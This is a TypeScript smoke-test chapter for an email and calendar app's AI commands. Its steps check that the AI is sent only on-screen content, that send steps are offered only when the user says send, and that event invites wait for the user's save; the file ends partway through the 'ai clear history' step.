// The smoke's ai plans chapter (smoke.ts CHAPTERS)
import { START, type Step } from './lib.ts';

export const aiPlans: Step[] = [
  // ---------- chapter: ai plans
  START('ai plans', true),
  // ai: what an ai: command sends is what the window shows (spec "What the LLM sees"): the list's rows in the window
  // (not one scrolled out of the list's box, above or below), the open thread with its files, the shown week, the
  // board's columns. A read gets a collapsed message's text and a file's text
  [
    'ai context list',
    `document.activeElement?.blur(); __key('Escape'); __key('1'); return __until(() => __S.screen === 'list' && document.querySelectorAll('.row').length, 2000).then(() => { const l = document.querySelector('.list'), rows = [...document.querySelectorAll('.row')], subj = (r) => r.querySelector('.subj').textContent; const meets = (r) => { const b = l.getBoundingClientRect(), x = r.getBoundingClientRect(); return x.bottom > Math.max(0, b.top) && x.top < Math.min(innerHeight, b.bottom); }; const check = (out) => { const c = __aiContext(), on = rows.filter(meets); if (c.view !== on.length + ' rows' || c.ids.length !== on.length || !c.ids.every((i) => /^c\\d+$/.test(i))) throw new Error('view ' + c.view + ', ids ' + c.ids + ', rows on screen ' + on.length); const gone = rows.find((r) => out(r.getBoundingClientRect()) && !on.some((o) => subj(o) === subj(r))); if (!gone) throw new Error('no row out of the window, ' + rows.length + ' rows'); if (c.text.includes(subj(gone))) throw new Error('sent a row out of the window: ' + subj(gone)); return c; }; l.style.maxHeight = '200px'; l.scrollTop = 0; const c = check((x) => x.top >= l.getBoundingClientRect().bottom); for (const id of ['compose', 'create-event']) if (!c.offers.includes(id)) throw new Error('not offered ' + id); if (c.offers.includes('change-text')) throw new Error('offered change-text'); if (!/^now: \\d{4}-\\d\\d-\\d\\d [a-z]{3} \\d\\d:\\d\\d, zone \\S+\\nme: /.test(c.text)) throw new Error('head ' + c.text.slice(0, 120)); l.scrollTop = l.scrollHeight; check((x) => x.bottom <= l.getBoundingClientRect().top); l.scrollTop = 0; l.style.maxHeight = ''; })`,
    undefined,
    0,
  ],
  [
    'ai context thread',
    `[...document.querySelectorAll('.row')].find((r) => r.textContent.includes('Poster layout')).click(); return __until(() => __S.screen === 'thread' && __S.msgs.length >= 3 && document.querySelector('.msg'), 2000).then(() => { const c = __aiContext(); if (c.view !== 'this thread' || !c.ids.includes('c1') || !c.ids.some((i) => /^m\\d+$/.test(i)) || !c.ids.includes('a1') || !c.text.includes('poster-final.pdf')) throw new Error(c.view + ': ' + c.ids); const shown = __S.msgs.filter((m, i) => __S.expanded.has(i)).map((m) => m.text).join('\\n'), i = __S.msgs.findIndex((m, i) => !m.draft && !__S.expanded.has(i) && !shown.includes(m.text)); if (i < 0) throw new Error('no collapsed message'); if (c.text.includes(__S.msgs[i].text)) throw new Error('sent a collapsed message'); for (const id of ['reply', 'trash', 'create-todo']) if (!c.offers.includes(id)) throw new Error('not offered ' + id); const q = __S.msgs.findIndex((m, i) => __S.expanded.has(i) && !__S.quotes.has(i) && m.text.includes(' wrote:')); if (q < 0) throw new Error('no folded quote'); if (c.text.includes(__S.msgs[q].text.slice(__S.msgs[q].text.indexOf('On ')))) throw new Error('sent a folded quote'); if (!c.text.includes('Final PDF attached.')) throw new Error('open message not sent'); const m = 'm' + (i + 1), was = __B.attachmentData; __B.attachmentData = async () => ({ name: 'poster.txt', type: 'text/plain', data: btoa('poster words') }); return Promise.all([c.read(m), c.read('a1'), c.read('m' + (q + 1))]).finally(() => { __B.attachmentData = was; }).then(([t, a, f]) => { if (t !== __S.msgs[i].text || a !== 'poster words' || f !== __S.msgs[q].text) throw new Error('read ' + JSON.stringify([t, a, f])); return c.read('a1'); }).then((a) => { if (a !== 'no text in it.') throw new Error('demo pdf read ' + a); }); })`,
    undefined,
    0,
  ],
  // today + 7 is in the next week whatever day the week starts on and whatever day today is
  [
    'ai context calendar',
    `return Promise.resolve(__run('create-event', { title: 'Ai next week', start: __day(7) })).then(() => { __key('2'); return __until(() => __S.screen === 'calendar' && document.querySelector('.wk'), 2000); }).then(() => { __press('today'); __press('next-week'); return __until(() => [...__S.cal.days.values()].some((d) => (d.list || []).some((x) => x.title === 'Ai next week')), 2000).catch(() => { throw new Error('next week not loaded'); }); }).then(() => { __press('today'); return __until(() => !document.querySelector('.wk [data-ev]') || ![...document.querySelectorAll('.wk [data-ev]')].some((e) => e.textContent.includes('Ai next week'))); }).then(() => { const c = __aiContext(), drawn = [...new Set([...document.querySelectorAll('.wk [data-ev]')].map((e) => e.dataset.ev))]; if (c.view !== 'this week' || !c.ids.length || !c.ids.every((i) => /^e\\d+$/.test(i)) || c.ids.length !== drawn.length) throw new Error(c.view + ': ' + c.ids + ', drawn ' + drawn.length); const t = [...document.querySelectorAll('.wk [data-ev]')].map((e) => e.querySelector('b')?.textContent ?? e.title).find((x) => !c.text.includes(x)); if (t !== undefined) throw new Error('not sent: ' + t); if (c.text.includes('Ai next week')) throw new Error('sent next week'); })`,
    undefined,
    0,
  ],
  [
    'ai context board',
    `return Promise.resolve(__run('create-todo', { title: 'Ai board todo', notes: 'ai todo notes' })).then(() => { __key('3'); __press('today'); return __until(() => __S.screen === 'board'); }).then(() => { document.querySelector('.tb-filter.on')?.click(); return __until(() => [...document.querySelectorAll('.tb-card .t')].some((t) => t.textContent === 'Ai board todo'), 2000); }).then(() => { [...document.querySelectorAll('.tb-card .t')].find((t) => t.textContent === 'Ai board todo').scrollIntoView({ block: 'nearest' }); const c = __aiContext(), t = c.ids.find((i) => /^t\\d+$/.test(i)); if (c.view !== 'the board' || !t) throw new Error(c.view + ': ' + c.ids); const missing = [...document.querySelectorAll('.tb-col')].filter((col) => { const r = col.getBoundingClientRect(); return r.right > 0 && r.left < innerWidth; }).flatMap((col) => { const b = col.querySelector('.tb-stack').getBoundingClientRect(); return [...col.querySelectorAll('.tb-card:not(.draft) .t')].filter((x) => { const r = x.getBoundingClientRect(); return r.bottom > b.top && r.top < b.bottom; }).map((x) => x.textContent); }).filter((x) => !c.text.includes(x)); if (missing.length || !c.text.includes('Ai board todo')) throw new Error('not sent: ' + missing); if (c.text.includes('ai todo notes')) throw new Error('sent notes up front'); const k = 't' + (c.text.split('\\n').filter((l) => /^t\\d+  /.test(l)).findIndex((l) => l.includes('Ai board todo')) + 1); return c.read(k).then((r) => { if (!r.includes('ai todo notes')) throw new Error('read ' + r); }); })`,
    undefined,
    0,
  ],
  // a column's cards scrolled out of its stack are not sent either
  [
    'ai context board column',
    `return Promise.all(['Ai col a', 'Ai col b', 'Ai col c'].map((title) => __run('create-todo', { title }))).then(() => __until(() => [...document.querySelectorAll('.tb-col.today .tb-card .t')].filter((t) => t.textContent.startsWith('Ai col')).length === 3, 2000)).then(() => { const st = document.querySelector('.tb-col.today .tb-stack'); st.style.maxHeight = '70px'; st.scrollTop = 0; try { const b = st.getBoundingClientRect(), out = [...st.querySelectorAll('.tb-card .t')].find((t) => t.getBoundingClientRect().top >= b.bottom), c = __aiContext(); if (!out) throw new Error('no card out of the column'); if (c.text.includes(out.textContent)) throw new Error('sent a card scrolled out: ' + out.textContent); const top = [...st.querySelectorAll('.tb-card .t, .tb-ev b')].find((t) => t.getBoundingClientRect().bottom > b.top); if (!top || !c.text.includes(top.textContent)) throw new Error('not sent: ' + top?.textContent); } finally { st.style.maxHeight = ''; } })`,
    undefined,
    0,
  ],
  // Sent's rows say who they went to, as the row shows
  [
    'ai context sent',
    `__key('1'); __key('g'); __key('t'); return __until(() => __S.screen === 'list' && __S.view === 'sent' && !__S.loading && document.querySelector('.row'), 2000).then(() => { const c = __aiContext(), l = c.text.split('\\n').find((x) => /^c\\d+  /.test(x)); if (!l || !l.includes('  to: ')) throw new Error('row ' + l); __key('g'); __key('i'); })`,
    undefined,
    0,
  ],
  // a message read is cut as a file is: its quoted history can be long
  [
    'ai context long message',
    `const was = __B.thread; __B.thread = async (...a) => (await was(...a)).map((m, i) => (i ? m : { ...m, text: 'long ' + 'w'.repeat(30000) })); const row = () => [...document.querySelectorAll('.row')].find((r) => r.textContent.includes('Lunch on Friday')); return __until(() => __S.screen === 'list' && __S.view === 'inbox' && !__S.loading && row(), 2000).then(() => { row().click(); return __until(() => __S.screen === 'thread' && __S.msgs[0]?.text.startsWith('long '), 2000); }).finally(() => { __B.thread = was; }).then(() => __aiContext().read('m1')).then((r) => { if (r.length > 20010 || !r.endsWith('[cut]')) throw new Error('read ' + r.length); document.activeElement?.blur(); __key('Escape'); __key('1'); return __until(() => __S.screen === 'list' && __S.view === 'inbox' && !__S.loading && !!document.querySelector('.row'), 2000); })`,
    undefined,
    0,
  ],
  // the ai: commands: hidden with no provider; a plan shows, is accepted, revised or rejected, and runs step by step.
  // __B.ai is a stub: each run takes the next of __aiReplies
  [
    'ai hidden off',
    `return __until(() => __S.screen === 'list' && __S.view === 'inbox' && !__S.loading && document.querySelector('.row'), 2000).then(() => { window.__aiOn = (on) => { const s = JSON.parse(localStorage.getItem('dude:settings') || '{}'); if (on) s.aiProvider = 'claude'; else delete s.aiProvider; localStorage.setItem('dude:settings', JSON.stringify(s)); }; __aiOn(false); window.__ai = []; window.__aiReplies = []; window.__aiPlan = (steps, answer = '') => ({ read: [], answer, steps: steps.map(([command, inputs]) => ({ command, inputs: JSON.stringify(inputs), note: '' })) }); window.__aiDiff = () => [...document.querySelectorAll('.ai .diff :is(del, ins)')].map((x) => (x.tagName === 'DEL' ? '-' : '+') + x.textContent); window.__aiStub = () => { __B.ai = async (req) => (__ai.push(req), { json: __aiReplies.shift(), usage: { input: 1, output: 1, cost: null, ms: 1 } }); __B.aiStop = async () => { __ai.push('stop'); }; }; __aiStub(); window.__aiThread = (c) => { const el = document.querySelectorAll('.row[data-i]')[Number(c.slice(1)) - 1], s = el.querySelector('.subj').textContent, l = __S.threads.filter((t) => t.subject === s); if (l.length !== 1) throw new Error(c + ' not one mail: ' + s); return l[0].id; }; window.__aiT = (id) => __S.threads.find((t) => t.id === id); window.__aiStart = (q) => { __press('ai-ask'); return __until(() => document.activeElement?.matches('.ai textarea[placeholder="ask what?"]')).then(() => { __type('.ai textarea', q); __key('Enter'); }); }; window.__aiText = (c) => document.querySelector('.ai .' + c)?.textContent ?? null; window.__aiStep = (n = 0) => { const li = document.querySelectorAll('.ai li')[n]; return li && { title: li.querySelector('.t').textContent, why: li.querySelector('.why')?.textContent ?? '', rows: Object.fromEntries([...li.querySelectorAll('dl > div')].map((d) => [d.querySelector('dt').textContent, d.querySelector('dd').textContent])), told: li.querySelector('.told')?.textContent ?? '' }; }; __key('k', { ctrlKey: true }); return __until(() => document.querySelector('.cmd input')); }).then(() => { __type('.cmd input', 'ai:'); return __until(() => __S.overlay?.q === 'ai:'); }).then(() => { if ([...document.querySelectorAll('.cmd li .t')].some((t) => t.textContent.startsWith('ai: '))) throw new Error('ai row with ai off'); __key('Escape'); __aiOn(true); })`,
    undefined,
    0,
  ],
  // the ready ai: commands: each shows only where it makes sense, and asks the provider with its own short prompt
  [
    'ai where',
    `window.__aiRows = () => { __key('k', { ctrlKey: true }); return __until(() => document.querySelector('.cmd input')).then(() => { __type('.cmd input', 'ai:'); return __until(() => __S.overlay?.q === 'ai:'); }).then(() => { const t = [...document.querySelectorAll('.cmd li .t')].map((x) => x.textContent).filter((x) => x.startsWith('ai: ')).sort().join(); __key('Escape'); return t; }); }; return __until(() => __S.screen === 'list' && !__S.overlay && document.querySelector('.row'), 2000).then(() => __aiRows()).then((t) => { if (t !== 'ai: Ask,ai: Clear History') throw new Error('inbox: ' + t); [...document.querySelectorAll('.row')].find((r) => r.textContent.includes('Poster layout')).click(); return __until(() => __S.screen === 'thread' && !!document.querySelector('.msg'), 2000); }).then(() => __aiRows()).then((t) => { if (t !== 'ai: Ask,ai: Clear History,ai: Draft Reply,ai: Event From Mail,ai: Summarize,ai: Todo From Mail') throw new Error('thread: ' + t); return __run('reply', { text: 'teh plan' }); }).then(() => __until(() => document.querySelector('[data-c="text"]'))).then(() => __aiRows()).then((t) => { if (!t.includes('ai: Fix Typos')) throw new Error('writing: ' + t); })`,
    undefined,
    0,
  ],
  [
    'ai fix typos',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['change-text', { text: 'the plan' }]])); return __cmd('ai: Fix Typos').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { const s = __aiDiff(); if (!s.includes('-teh') || !s.includes('+the')) throw new Error('step ' + JSON.stringify(__aiStep(0))); if (!/typos/i.test(__ai[0].turns[0].text)) throw new Error('asked ' + __ai[0].turns[0].text); if (/\\nsend(-later|-and-mark-done)? \\(/.test(__ai[0].system)) throw new Error('send offered to Fix Typos'); __key('Enter'); return __until(() => !document.querySelector('.ai') && __val('[data-c="text"]').startsWith('the plan')); })`,
    undefined,
    0,
  ],
  // with a draft open: send is offered only when the typed line says send, Draft Reply's too; and a Change Text step
  // after another step, whose base is not known, shows all its text
  [
    'ai send only when said',
    `const sends = (r) => /\\nsend(-later|-and-mark-done)? \\(/.test(r.system); __ai.length = 0; __aiReplies.push({ read: [], answer: 'ok.', steps: [] }); return __cmd('ai: Draft Reply').then(() => __until(() => document.activeElement?.matches('.ai textarea[placeholder="reply says what?"]'))).then(() => { __type('.ai textarea', 'yes, tuesday'); __key('Enter'); return __until(() => __aiText('ai-a') === 'ok.'); }).then(() => { if (!__S.composer || sends(__ai[0])) throw new Error('send offered to Draft Reply, no send typed'); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { __ai.length = 0; __aiReplies.push(__aiPlan([['reply', { text: 'yes.' }], ['change-text', { text: 'the plan, and a line never shown' }], ['send', {}]])); return __aiStart('fix it and send it'); }).then(() => __until(() => document.querySelectorAll('.ai li').length === 3)).then(() => { if (!sends(__ai[0])) throw new Error('send not offered'); const s = __aiStep(1); if (s.title !== 'Change Text' || JSON.stringify(s.rows) !== JSON.stringify({ text: 'the plan, and a line never shown' })) throw new Error('step 2 ' + JSON.stringify(s)); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // a long plan: PageDown and PageUp scroll it from the field, and a reply's line breaks show
  [
    'ai plan scrolls',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['reply', { text: 'first para.\\n\\n' + 'a long line of the reply. '.repeat(400) }], ...Array.from({ length: 8 }, () => ['star', { target: 'c1', starred: true }])])); const ol = () => document.getElementById('ai-steps'), box = () => document.querySelector('.ai dd.box'); return __aiStart('reply long').then(() => __until(() => document.querySelector('.ai li'))).then(() => { const b = box(), cs = getComputedStyle(b); if (cs.whiteSpace !== 'pre-wrap' || cs.borderTopStyle !== 'solid') throw new Error('box ' + cs.whiteSpace + ' ' + cs.borderTopStyle); if (b.scrollHeight <= b.clientHeight || b.clientHeight > innerHeight * 0.4) throw new Error('box not capped: ' + b.clientHeight); if (!/mono/i.test(getComputedStyle(document.querySelector('.ai dt')).fontFamily)) throw new Error('dt font'); if (ol().scrollHeight <= ol().clientHeight) throw new Error('plan not long'); __key('PageDown'); return __until(() => box().scrollTop > 0 && ol().scrollTop === 0); }).then(() => { __key('PageUp'); return __until(() => box().scrollTop === 0); }).then(() => { box().scrollTop = box().scrollHeight; __key('PageDown'); return __until(() => ol().scrollTop > 0); }).then(() => { if (!document.activeElement?.matches('.ai textarea')) throw new Error('focus ' + document.activeElement?.outerHTML); __key('PageUp'); return __until(() => ol().scrollTop === 0); }).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai event from mail',
    `__ai.length = 0; __aiReplies.push({ read: ['a1'], answer: '', steps: [] }, __aiPlan([['create-event', { title: 'Poster', start: __day(2) + 'T10:00' }]])); return __cmd('ai: Event From Mail').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { const t = __ai[1]?.turns.at(-1).text; if (!t?.includes('[a1]\\nno text in it.')) throw new Error('read ' + t); if (!/event/i.test(__ai[0].turns[0].text)) throw new Error('asked ' + __ai[0].turns[0].text); __key('Enter'); return __until(() => __toast() === 'event in calendar.', 2000); })`,
    undefined,
    0,
  ],
  // with no send said, an event with guests is not made: its form opens filled, and only the user's save sends invites.
  // A step that would mail someone its plan did not show stops
  [
    'ai event guests no send',
    `const mk = __B.calCreate, inv = __B.invite, sent = []; __B.calCreate = async (ev) => (sent.push(ev), mk(ev)); __B.invite = inv && (async (ev) => (sent.push(ev), inv(ev))); __ai.length = 0; __aiReplies.push(__aiPlan([['create-event', { title: 'Poster review', start: __day(2) + 'T10:00', end: __day(2) + 'T11:00', guests: ['ann@x.fi', 'bob@y.fi'], notes: 'bring the pdf' }]])); return __cmd('ai: Event From Mail').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { const t = __aiStep(0); if (t.told !== 'opens form filled. no invites till you save.' || document.querySelector('.ai li.marked')) throw new Error('step ' + JSON.stringify(t)); if (Object.keys(t.rows).join() !== 'title,when,notes,guests' || /\\d{4}-\\d\\d-\\d\\dT|T\\d\\d:/.test(t.rows.when) || t.rows.guests !== 'ann@x.fi, bob@y.fi') throw new Error('rows ' + JSON.stringify(t.rows)); if (!__ai[0].system.includes('did not say send') || /\\n(send|rsvp)[-a-z]* \\(/.test(__ai[0].system)) throw new Error('offered a send'); __key('Enter'); return __until(() => !document.querySelector('.ai') && __S.eventForm?.kind === 'new' && __toast() === 'event ready. check it. Ctrl+Enter saves, sends invites.', 2000); }).then(() => { const f = __S.eventForm; if (f.title !== 'Poster review' || f.guests !== 'ann@x.fi, bob@y.fi' || f.notes !== 'bring the pdf' || !/10\\.00-11\\.00$/.test(f.when) || __val('[data-e="title"]') !== 'Poster review') throw new Error('form ' + JSON.stringify(f)); return __until(() => document.activeElement?.dataset.e === 'title', 1000).catch(() => { throw new Error('focus ' + document.activeElement?.outerHTML.slice(0, 120)); }).then(() => new Promise((r) => setTimeout(r, 200))); }).then(() => { __B.calCreate = mk; __B.invite = inv; if (sent.length) throw new Error('sent ' + JSON.stringify(sent)); __key('Escape'); return __until(() => !__S.eventForm); }).then(() => { let e = ''; try { __run('create-event', { title: 'Not shown', start: __day(3) + 'T10:00', guests: ['ann@x.fi', 'eve@z.fi'] }, true, ['ann@x.fi']); } catch (x) { e = x.message; } if (e !== 'would mail eve@z.fi, not in plan. stopped.') throw new Error('unshown guest: ' + e); })`,
    undefined,
    0,
  ],
  // with no send said only one step a plan opens a form: a second would take the first's place
  [
    'ai two forms no send',
    `__ai.length = 0; const p = __aiPlan([['create-event', { title: 'Form one', start: __day(2) + 'T10:00', guests: ['ann@x.fi'] }], ['create-event', { title: 'Form two', start: __day(2) + 'T12:00', guests: ['bob@y.fi'] }]]); __aiReplies.push(p, p); return __cmd('ai: Event From Mail').then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 2: one event form at a time. say "ok, send it", or ask again.')).then(() => { if (!__ai[1].turns.at(-1).text.includes('one form a plan') || __S.eventForm) throw new Error('told ' + __ai[1].turns.at(-1).text); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // a send after Instant Intro names the intro's people: the last mail's reply all, its sender in Bcc
  [
    'ai intro send',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['instant-intro', { target: 'c1' }], ['send', {}]])); return __aiStart('intro them and send it').then(() => __until(() => document.querySelectorAll('.ai li').length === 2)).then(() => { const st = __aiStep(1), t = st.told, m = __S.msgs.filter((x) => !x.draft).at(-1); if (st.title !== 'Send' || !/^sends mail to [^ ,]+@[^ ,]+(, [^ ,]+@[^ ,]+)*\\.$/.test(t) || !t.includes(m.from.address)) throw new Error('step ' + JSON.stringify(st)); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // a file's read: the worker's start is not in its 3 s (ready at 2.5 s, text 1 s later: kept), and a read that takes
  // over 3 s is killed with no text. A stand-in Worker, for the time only
  [
    'ai file worker',
    `const Real = window.Worker, t = (q, slow) => { window.Worker = class { constructor() { this.up = Date.now() + (slow ? 0 : 2500); setTimeout(() => this.onmessage?.({ data: 'ready' }), this.up - Date.now()); } postMessage() { /* as a real one: what came before its start is read after it */ if (!slow) setTimeout(() => this.onmessage?.({ data: 'from worker' }), Math.max(0, this.up - Date.now()) + 1000); } terminate() {} }; __ai.length = 0; __aiReplies.push({ read: ['a1'], answer: '', steps: [] }, __aiPlan([], 'ok.')); const t0 = Date.now(); return __aiStart(q).then(() => __until(() => __aiText('ai-a') === 'ok.', 6000)).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')).then(() => ({ read: __ai[1]?.turns.at(-1).text, ms: Date.now() - t0 })); }); }; return t('read a1', false).then((r) => { if (!r.read?.includes('[a1]\\nfrom worker')) throw new Error('slow start: ' + r.read); return t('read a1 again', true); }).then((r) => { if (!r.read?.includes('[a1]\\nno text in it.') || r.ms < 2900) throw new Error('not killed: ' + r.read + ' ' + r.ms); }).finally(() => { window.Worker = Real; })`,
    undefined,
    0,
  ],
  [
    'ai todo from mail',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['create-todo', { title: 'Ai print poster', day: __day(1), mail: 'c1' }]])); return __cmd('ai: Todo From Mail').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { if (!/todo/i.test(__ai[0].turns[0].text)) throw new Error('asked ' + __ai[0].turns[0].text); __key('Enter'); return __until(() => (JSON.parse(localStorage.getItem('dude:todos') || '[]')).some((t) => t.title === 'Ai print poster'), 2000); }).then(() => { const t = JSON.parse(localStorage.getItem('dude:todos')).find((t) => t.title === 'Ai print poster'); if (t.day !== __day(1) || t.mails.length !== 1 || !t.mails[0].subject.includes('Poster layout')) throw new Error('todo ' + JSON.stringify(t).slice(0, 300)); })`,
    undefined,
    0,
  ],
  [
    'ai summarize',
    `__ai.length = 0; __aiReplies.push({ read: [], answer: 'they want the poster.', steps: [] }); return __cmd('ai: Summarize').then(() => __until(() => __aiText('ai-a') === 'they want the poster.')).then(() => { if (document.querySelector('.ai li')) throw new Error('a step'); if (!__ai[0].turns.at(-1).text.startsWith('Summarize')) throw new Error('asked ' + __ai[0].turns.at(-1).text); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // only with SMOKE_AI_REQUESTS=FILE: each ready command's first request on the demo's poster thread, written to FILE
  // for scripts/ai-rate.mjs (no step runs without it)
  ...(process.env.SMOKE_AI_REQUESTS
    ? [
        [
          'ai capture',
          `window.__aiReqs = []; __B.ai = () => new Promise(() => {}); const cap = async (id, line) => { __aiReqs.push(await __aiCapture(id, line)); }; return (async () => { await cap('ai-ask', 'what should I do today?'); await cap('ai-ask', 'thank omar for the final poster and send it'); await cap('ai-ask', "draft a thanks to omar for the poster, don't send it"); await cap('ai-summarize'); await cap('ai-event-from-mail'); await cap('ai-todo-from-mail'); await cap('ai-draft-reply', 'yes, tuesday works'); await cap('ai-draft-reply', 'yes, tuesday works. send it.'); await cap('ai-draft-reply', "yes, tuesday works. don't send it yet."); await cap('ai-draft-reply', "thanks! I'll send the printed copies on tuesday"); if (!__S.composer) { __press('reply'); await __until(() => document.querySelector('[data-c="text"]')); } __type('[data-c="text"]', 'teh poster is redy, see you tomorow.'); await __until(() => __val('[data-c="text"]').startsWith('teh poster')); await cap('ai-fix-typos'); __aiStub(); })()`,
          undefined,
          0,
        ] as [string, string, string?, number?],
      ]
    : []),
  // send only for Draft Reply, and only when the line says send; a reply step shows the reply already written that
  // its text goes above, since a send after sends both
  [
    'ai draft reply send',
    `const sends = (r) => /\\nsend \\(Send\\)/.test(r.system), again = __aiPlan([['reply', { text: 'x' }], ['send', {}]]); return Promise.resolve(__run('discard-draft')).then(() => __until(() => !__S.composer)).then(() => { __ai.length = 0; __aiReplies.push(again, again); return __cmd('ai: Draft Reply'); }).then(() => __until(() => document.activeElement?.matches('.ai textarea[placeholder="reply says what?"]'))).then(() => { __type('.ai textarea', 'yes, tuesday'); __key('Enter'); return __until(() => __aiText('ai-msg')?.startsWith('ai: no plan.')); }).then(() => { if (sends(__ai[0]) || !__aiText('ai-msg').includes('“send”')) throw new Error('send offered: ' + __aiText('ai-msg')); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { __ai.length = 0; __aiReplies.push({ read: [], answer: 'ok.', steps: [] }); return __aiStart('send it'); }).then(() => __until(() => __aiText('ai-a') === 'ok.')).then(() => { if (sends(__ai[0])) throw new Error('send offered to ai: Ask'); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => __run('reply', { text: 'old words.' })).then(() => __until(() => __S.composer?.text.startsWith('old words.'))).then(() => { __ai.length = 0; __aiReplies.push(__aiPlan([['reply', { text: 'new words.' }], ['send', {}]])); return __cmd('ai: Draft Reply'); }).then(() => __until(() => document.activeElement?.matches('.ai textarea[placeholder="reply says what?"]'))).then(() => { __type('.ai textarea', 'ok, send it'); __key('Enter'); return __until(() => document.querySelectorAll('.ai li').length === 2); }).then(() => { const s = __aiStep(0); if (s.rows.text !== 'new words.' || !s.rows['above draft']?.startsWith('old words.')) throw new Error('step ' + JSON.stringify(s)); if (!sends(__ai[0])) throw new Error('send not offered'); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // no composer open: a reply step makes one, and send is offered for the step after it
  [
    'ai draft reply',
    `return Promise.resolve(__run('discard-draft')).then(() => __until(() => !__S.composer)).then(() => { __ai.length = 0; __aiReplies.push(__aiPlan([['reply', { text: window.__aiLong = 'yes, tuesday works. ' + 'the room is booked from nine, bring the poster and the stand, and tell jun the plan. '.repeat(3) }], ['send', {}]])); return __cmd('ai: Draft Reply'); }).then(() => __until(() => document.activeElement?.matches('.ai textarea[placeholder="reply says what?"][aria-label="reply says what?"]'))).then(() => { __type('.ai textarea', 'yes, tuesday. send it'); __key('Enter'); return __until(() => document.querySelectorAll('.ai li').length === 2); }).then(() => { const mk = document.querySelector('.ai li.marked'); if (!__aiText('ai-foot').startsWith('Ctrl+Enter accepts') || mk?.querySelector('.t').textContent !== 'Send' || !/^sends mail to [^ ]+@[^ ]+.$/.test(mk.querySelector('.told')?.textContent)) throw new Error('foot ' + __aiText('ai-foot') + ', send step ' + mk?.textContent); const r = __aiStep(0); if (r.title !== 'Reply' || JSON.stringify(r.rows) !== JSON.stringify({ text: __aiLong })) throw new Error('reply step ' + JSON.stringify(r)); if (!/\\nsend \\(Send\\)/.test(__ai[0].system)) throw new Error('send not offered'); if (!__ai[0].turns[0].text.endsWith('yes, tuesday. send it')) throw new Error('asked ' + __ai[0].turns[0].text); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { if (__S.composer) throw new Error('composer opened'); __ai.length = 0; document.activeElement?.blur(); __key('Escape'); __key('1'); return __until(() => __S.screen === 'list' && __S.view === 'inbox' && !__S.loading && !!document.querySelector('.row'), 2000); })`,
    undefined,
    0,
  ],
  [
    'ai ask answer',
    `__aiReplies.push({ read: [], answer: 'not much.', steps: [] }); return __cmd('ai: Ask').then(() => __until(() => document.activeElement?.matches('.ai textarea[placeholder="ask what?"]'))).then(() => { const d = document.querySelector('.ai'); if (d.getAttribute('role') !== 'dialog' || d.getAttribute('aria-label') !== 'ai: Ask' || __aiText('ai-foot') !== 'Enter asks · Shift+Enter new line · ↑ history · Esc closes') throw new Error('ask: ' + d.outerHTML); __type('.ai textarea', 'what is up?'); __key('Enter'); return __until(() => __aiText('ai-a') === 'not much.'); }).then(() => { const r = __ai[0]; if (!r.turns[0].text.endsWith('what is up?') || !r.system.includes('c1')) throw new Error('asked ' + JSON.stringify(r).slice(0, 300)); if (__aiText('ai-foot') !== 'Enter or Esc closes' || document.querySelector('.ai li')) throw new Error('foot ' + __aiText('ai-foot')); __key('Enter'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // the lines sent before: ↑ on the field's first line the one before, ↓ back to what was typed. Shift+Enter a new
  // line, Enter sends all of it; ↑ inside a text of lines moves the caret
  [
    'ai history',
    `const kept = () => JSON.parse(localStorage.getItem('dude:ai:history') || '[]'), f = () => document.querySelector('.ai textarea'), k = kept(); if (k[0] !== 'what is up?' || k.length < 2) throw new Error('kept ' + JSON.stringify(k)); __aiReplies.push({ read: [], answer: 'two lines.', steps: [] }); return __cmd('ai: Ask').then(() => __until(() => document.activeElement === f())).then(() => { __type('.ai textarea', 'half typed'); if (__key('ArrowUp') || __val('.ai textarea') !== k[0]) throw new Error('up ' + __val('.ai textarea')); __key('ArrowUp'); if (__val('.ai textarea') !== k[1] || __S.overlay.typed !== k[1]) throw new Error('up 2 ' + __val('.ai textarea')); __key('ArrowDown'); __key('ArrowDown'); if (__val('.ai textarea') !== 'half typed') throw new Error('down ' + __val('.ai textarea')); if (!__key('ArrowDown') || __val('.ai textarea') !== 'half typed') throw new Error('down past the draft'); __type('.ai textarea', 'line one'); const h = f().offsetHeight; if (!__key('Enter', { shiftKey: true }) || __S.overlay?.phase !== 'ask') throw new Error('shift enter taken'); document.execCommand('insertLineBreak'); document.execCommand('insertText', false, 'line two'); if (__val('.ai textarea') !== 'line one\\nline two' || __S.overlay.typed !== 'line one\\nline two') throw new Error('lines ' + JSON.stringify(__val('.ai textarea'))); if (f().offsetHeight <= h) throw new Error('not grown ' + h); f().setSelectionRange(12, 12); if (!__key('ArrowUp') || __val('.ai textarea') !== 'line one\\nline two') throw new Error('up mid text ' + __val('.ai textarea')); f().setSelectionRange(3, 3); if (!__key('ArrowDown')) throw new Error('down mid text'); __key('Enter'); return __until(() => __aiText('ai-a') === 'two lines.'); }).then(() => { if (!__ai.at(-1).turns[0].text.endsWith('line one\\nline two')) throw new Error('asked ' + __ai.at(-1).turns[0].text); if (kept()[0] !== 'line one\\nline two') throw new Error('kept ' + JSON.stringify(kept())); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai clear history',
